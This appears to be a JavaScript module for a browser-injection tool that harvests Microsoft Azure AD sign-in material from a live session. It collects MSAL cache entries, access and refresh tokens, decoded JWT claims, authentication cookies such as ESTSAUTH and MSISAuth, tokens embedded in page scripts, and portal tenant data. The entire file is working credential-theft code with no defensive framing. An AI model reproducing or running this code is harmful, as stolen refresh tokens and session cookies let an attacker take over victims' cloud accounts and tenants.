// Extract Azure AD and MSAL tokens from browser session
(async function(args, report) {
  var result = { tokens: [], msalCache: [], cookies: [], url: window.location.href, timestamp: Date.now() };

  function addToken(source, key, value, extra) {
    var entry = { source: source, key: key, timestamp: Date.now() };
    if (typeof value === 'string') {
      entry.value = value.substring(0, 4096);
      entry.length = value.length;
    } else {
      entry.value = value;
    }
    if (extra) {
      for (var p in extra) entry[p] = extra[p];
    }
    result.tokens.push(entry);
  }

  function parseJwt(token) {
    try {
      var parts = token.split('.');
      if (parts.length !== 3) return null;
      var payload = parts[1].replace(/-/g, '+').replace(/_/g, '/');
      var decoded = atob(payload);
      return JSON.parse(decoded);
    } catch(e) { return null; }
  }

  function scanStorage(storage, storageName) {
    try {
      for (var i = 0; i < storage.length; i++) {
        var key = storage.key(i);
        var value = storage.getItem(key);
        if (!value) continue;

        if (/^msal\./i.test(key) || /msal/i.test(key)) {
          var entry = { key: key, source: storageName };
          try {
            entry.parsed = JSON.parse(value);
            if (entry.parsed.secret) {
              var claims = parseJwt(entry.parsed.secret);
              if (claims) {
                entry.claims = {
                  aud: claims.aud,
                  iss: claims.iss,
                  exp: claims.exp,
                  upn: claims.upn || claims.preferred_username,
                  tid: claims.tid,
                  scp: claims.scp
                };
                entry.expired = claims.exp ? (claims.exp * 1000 < Date.now()) : null;
              }
            }
          } catch(e) {
            entry.raw = value.substring(0, 2048);
          }
          result.msalCache.push(entry);
          continue;
        }

        if (/access.?token|refresh.?token|id.?token|azure|aad|\.microsoftonline\.|graph\.microsoft/i.test(key)) {
          var extra = {};
          try {
            var parsed = JSON.parse(value);
            if (parsed.accessToken || parsed.access_token) {
              extra.tokenType = 'access_token';
              var t = parsed.accessToken || parsed.access_token;
              var claims = parseJwt(t);
              if (claims) {
                extra.claims = { aud: claims.aud, exp: claims.exp, upn: claims.upn, tid: claims.tid };
                extra.expired = claims.exp ? (claims.exp * 1000 < Date.now()) : null;
              }
            }
            if (parsed.refreshToken || parsed.refresh_token) {
              addToken(storageName, key + ':refresh_token', parsed.refreshToken || parsed.refresh_token, { tokenType: 'refresh_token' });
            }
          } catch(e) {}
          addToken(storageName, key, value, extra);
        }
      }
    } catch(e) {}
  }

  try { scanStorage(sessionStorage, 'sessionStorage'); } catch(e) {}
  try { scanStorage(localStorage, 'localStorage'); } catch(e) {}

  var azureCookieNames = [
    'ESTSAUTH', 'ESTSAUTHPERSISTENT', 'ESTSAUTHLIGHT',
    'SignInStateCookie', 'CCState', 'buid', 'esctx',
    'x-ms-gateway-slice', 'stsservicecookie',
    'ch', 'fpc', 'MSPAuth', 'MSPProf', 'MSPRequ',
    'MSPOK', 'OIDCAuthCookie', 'MSISAuth', 'MSISAuthenticated',
    'MSISLoopDetectionCookie'
  ];
  var azureCookieSet = {};
  for (var n = 0; n < azureCookieNames.length; n++) {
    azureCookieSet[azureCookieNames[n].toLowerCase()] = true;
  }

  try {
    var raw = document.cookie;
    if (raw) {
      var pairs = raw.split(';');
      for (var i = 0; i < pairs.length; i++) {
        var pair = pairs[i].trim();
        var eqIdx = pair.indexOf('=');
        if (eqIdx < 0) continue;
        var name = pair.substring(0, eqIdx).trim();
        var value = pair.substring(eqIdx + 1).trim();

        if (azureCookieSet[name.toLowerCase()] || /azure|microsoft|aad|ests|msis/i.test(name)) {
          result.cookies.push({
            name: name,
            value: value.substring(0, 2048),
            length: value.length,
            domain: window.location.hostname
          });
        }
      }
    }
  } catch(e) {}

  try {
    var scripts = document.querySelectorAll('script');
    for (var s = 0; s < scripts.length; s++) {
      var content = scripts[s].textContent;
      if (!content || content.length > 500000) continue;

      var tokenPatterns = [
        { re: /["']?(access_?[Tt]oken|accessToken)["']?\s*[:=]\s*["']([^"']+)["']/g, type: 'access_token' },
        { re: /["']?(refresh_?[Tt]oken|refreshToken)["']?\s*[:=]\s*["']([^"']+)["']/g, type: 'refresh_token' },
        { re: /["']?(id_?[Tt]oken|idToken)["']?\s*[:=]\s*["']([^"']+)["']/g, type: 'id_token' }
      ];

      for (var p = 0; p < tokenPatterns.length; p++) {
        var match;
        tokenPatterns[p].re.lastIndex = 0;
        while ((match = tokenPatterns[p].re.exec(content)) !== null) {
          if (match[2].length > 20) {
            addToken('script[' + s + ']', match[1], match[2], { tokenType: tokenPatterns[p].type });
          }
        }
      }
    }
  } catch(e) {}

  try {
    var portalData = window.__Portal || window.__portalConfiguration || window.FxEnvironment;
    if (portalData) {
      result.portalConfig = {};
      if (portalData.tenantId || portalData.TenantId) result.portalConfig.tenantId = portalData.tenantId || portalData.TenantId;
      if (portalData.user) result.portalConfig.user = portalData.user;
      if (portalData.subscriptions) result.portalConfig.subscriptionCount = portalData.subscriptions.length;
    }
  } catch(e) {}

  return result;
})
